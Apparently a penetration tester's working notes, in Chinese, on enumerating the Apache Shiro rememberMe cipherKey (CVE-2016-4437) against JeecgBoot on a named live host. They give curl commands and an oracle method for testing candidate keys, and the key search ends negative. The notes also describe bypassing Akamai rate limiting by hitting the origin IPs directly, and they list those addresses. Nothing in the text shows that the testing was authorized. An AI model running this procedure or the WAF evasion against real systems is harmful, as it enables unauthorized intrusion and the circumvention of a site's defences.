# Shiro rememberMe deleteMe 判据的端点/状态污染 + 52 公开 key 全否

## 结论（task#10 / affiliates.yubit.com，2026-11-18）
JeecgBoot `/aff_boot` 的 CookieRememberMeManager 分支活着，但 cipherKey 不属于 ShiroScan 51 个公开默认 key，也不属于 JeecgBoot 常见 key `fCq+/sbmR4MALhaUYvJzXQ==`。52 个 key 各配有效 SimplePrincipalCollection 密文，投递到 `/aff_boot/sys/common/upload` 全部 deleteMe=2。CVE-2016-4437 公开默认 key 轴关闭。

## 两个曾导致误判的坑
1) **载荷类型**：URLDNS/HashMap 序列化对象 cast 成 `PrincipalCollection` 必抛异常 → 无论 key 是否正确都走失败分支（deleteMe=2）。key 枚举必须用 `SimplePrincipalCollection` 载荷（纯数据类，非 gadget）。
2) **端点/状态污染**：deleteMe 基线不是恒定的。
   - `/aff_boot/sys/common/upload`（anon 上传面）：无 cookie=1、`deleteMe`=1、随机 base64=2 → 符合「1=命中 / 2=不匹配」。
   - `/aff_boot/sys/login` 处于「Too many failed login attempts」分支时：无 cookie=0、随机 base64=1 → 与上面相反，1 不代表命中，不能用于判 key。

## 可复现最小流程（源码语义：shiro-core 1.2.6，AES-128-CBC/PKCS5，密文前缀 16B 随机 IV）
```bash
# 1) 从 nuclei shiro_encrypted_keys.txt 取 key:cipher；离线用 shiro-core AesCipherService 解出
#    393B SimplePrincipalCollection 明文并 readObject 验证（DESER_OK）
# 2) 对每个候选 key 用同一明文 + 随机 IV 重新加密，base64 作 cookie 值
# 3) 对照 + 投递（任一 anon 且会走 rememberMe 的端点；注意先验证基线方向）
curl -sS -k --noproxy '*' -D h1 -o /dev/null -X POST -d '{}' -H 'Content-Type: application/json' \
  https://<host>/<prefix>/sys/common/upload                          # 无 cookie → 期望 1
curl ... -H 'Cookie: rememberMe=deleteMe' ...                        # 阴性对照 → 期望 1
curl ... -H 'Cookie: rememberMe=AAAA' ...                            # 伪 key 对照 → 期望 2
curl ... -H "Cookie: rememberMe=$B64_FOR_CANDIDATE_KEY" ...          # 2=不匹配，1=命中
```
计数：`grep -ci 'rememberMe=deleteMe' h1`（保留重复 Set-Cookie，别用 dict 去重）。

## 绕 Akamai 限速的信道（重要）
Akamai 对同一出口约 11 次 POST 后即 403 Reference #18 并持续封禁。affiliates 同样有 EdgeOne 回源面：
```bash
curl --noproxy '*' --resolve affiliates.yubit.com:443:43.159.106.108 \
  -X POST -d '{}' -H 'Content-Type: application/json' https://affiliates.yubit.com/aff_boot/sys/common/upload
# 响应 server: elb 即直达源站；备用 43.174.57.187 / 43.174.224.103 / 43.174.225.102，串行 2s 稳定
```

## 残留边界
若部署把 cipher 改成非默认算法/无 IV 前缀，本判据对正确 key 也会显示 2；但公开默认利用面（51 ShiroScan key + Jeecg 常见 key + 默认 AesCipherService）已被覆盖，按「cipherKey 非公开默认值」收口。